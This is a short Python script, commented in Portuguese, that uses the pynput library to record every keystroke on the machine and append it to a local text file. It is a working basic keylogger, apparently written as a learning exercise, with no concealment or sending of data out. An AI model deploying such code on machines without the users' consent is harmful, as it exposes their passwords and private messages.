
from pynput import keyboard

salvar= "digito.txt"

def pressionar(tecla):
    """
    Ao prescionar uma tecla essa tecla e salva no arquivo "digito.txt".

    tecla.char: obtém o caractere.

    except: trata a situação em que o atributo não existe.
    str(tecla): transforma a teclas esc, enter.. em texto.

    open(): abre o arquivo.
    "a": acrescenta a tecla digitada.
    encoding="utf-8": a configura;ao do teclado.
    arquivo: variável que representa o arquivo aberto.

    write() escreve o conteúdo.
    \n= quebra de linha.
    
    """
    try:
        texto = tecla.char

    except AttributeError:
        texto = str(tecla)

    
    with open(salvar, "a", encoding="utf-8") as arquivo:
        arquivo.write(texto + "\n")


# Inicia o monitoramento
with keyboard.Listener(
    on_press=pressionar
) as ouvinte:

    ouvinte.join()
